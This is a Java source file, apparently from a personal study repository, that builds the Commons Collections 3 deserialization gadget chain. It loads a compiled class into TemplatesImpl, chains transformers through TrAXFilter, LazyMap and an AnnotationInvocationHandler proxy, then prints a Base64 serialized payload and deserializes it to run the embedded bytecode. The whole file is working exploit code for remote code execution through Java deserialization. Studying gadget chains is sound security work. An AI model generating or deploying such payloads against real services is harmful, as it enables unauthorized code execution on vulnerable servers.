package CC3;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.codec.binary.Base64;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;
import org.apache.commons.collections.map.TransformedMap;
import utils.Deserializer;
import utils.Serializer;

import javax.xml.transform.Templates;
import javax.xml.transform.TransformerConfigurationException;
import java.io.FileInputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;

public class CC3 {

    public static void main(String[] args) throws Exception {
        TemplatesImpl templates = new TemplatesImpl();

        Field nameField = templates.getClass().getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"aaa");

        byte[]code = Files.readAllBytes(Paths.get("/Users/zhangmingyu/developer/MyRepository/JavaUnserialLearning/target/classes/CC3/Eval.class"));
        byte[][] codes = {code};
        Field bytecodesField = templates.getClass().getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);
        bytecodesField.set(templates,codes);

        Field tfactoryField = templates.getClass().getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates,new TransformerFactoryImpl());

//        templates.newTransformer();

//        🏷️这个东西可以调用某个类的构造函数
        InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates});
//        instantiateTransformer.transform(TrAXFilter.class);

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                instantiateTransformer

        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        LazyMap lazyMap = (LazyMap) LazyMap.decorate(new HashMap(), chainedTransformer);

        Class<?> aClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> declaredConstructor = aClass.getDeclaredConstructor(Class.class, Map.class);
        declaredConstructor.setAccessible(true);
        // AnnotationInvocationHandler类实现自InvocationHandler接口
        InvocationHandler ih = (InvocationHandler)declaredConstructor.newInstance(Target.class, lazyMap);  // 注意这里传入lazpMap，给memberValues赋值
        Map mapProxy = (Map) Proxy.newProxyInstance(LazyMap.class.getClassLoader(), new Class[]{Map.class}, ih);

        Object o = declaredConstructor.newInstance(Target.class, mapProxy);

        byte[] serialize = Serializer.serialize(o);
        String base64Encoded = Base64.encodeBase64String(serialize);
        System.out.println("Base64 Payload:\n" + base64Encoded);
        Object deserialize = Deserializer.deserialize(serialize);
        System.out.println(deserialize);

    }
}
